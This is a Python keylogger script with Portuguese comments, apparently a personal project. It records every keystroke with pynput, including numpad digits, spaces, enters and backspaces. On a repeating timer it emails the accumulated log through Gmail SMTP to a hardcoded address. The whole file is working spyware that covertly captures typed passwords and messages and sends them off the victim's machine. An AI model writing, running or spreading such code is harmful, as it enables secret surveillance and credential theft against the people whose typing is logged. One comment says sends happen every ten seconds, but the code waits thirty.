from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

# CONFIGURAÇÕES DE E-MAIL
EMAIL_ORIGEM = "keylogger.230196@gmail.com"
EMAIL_DESTINO = "keylogger.230196@gmail.com"
#SENHA_EMAIL = Este arquivo ocultei, mais foi utulizado no projeto.

log = ""

# Mapeamento do teclado numérico (Numpad)
NUMPAD = {
    96: "0", 97: "1", 98: "2", 99: "3", 100: "4",
    101: "5", 102: "6", 103: "7", 104: "8", 105: "9",
    106: "*", 107: "+", 109: "-", 110: ".", 111: "/"
}

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
            log = ""  # Limpa o log somente após enviar com sucesso
        except Exception as e:
            print("Erro ao enviar", e)

    # Reagenda o próximo envio para daqui a 10 segundos
    Timer(30, enviar_email).start()

def on_press(key):
    global log

    # 1. Teclas normais (letras, números da fileira de cima, símbolos)
    if hasattr(key, "char") and key.char is not None:
        log += key.char
        return

    # 2. Teclas do teclado numérico (Numpad)
    if hasattr(key, "vk") and key.vk in NUMPAD:
        log += NUMPAD[key.vk]
        return

    # 3. Teclas especiais
    if key == keyboard.Key.space:
        log += " "
    elif key == keyboard.Key.enter:
        log += "\n"
    elif key == keyboard.Key.backspace:
        log += "[<]"
    else:
        pass  # Ignorar control, shift, etc...

# Inicia o keylogger e o envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()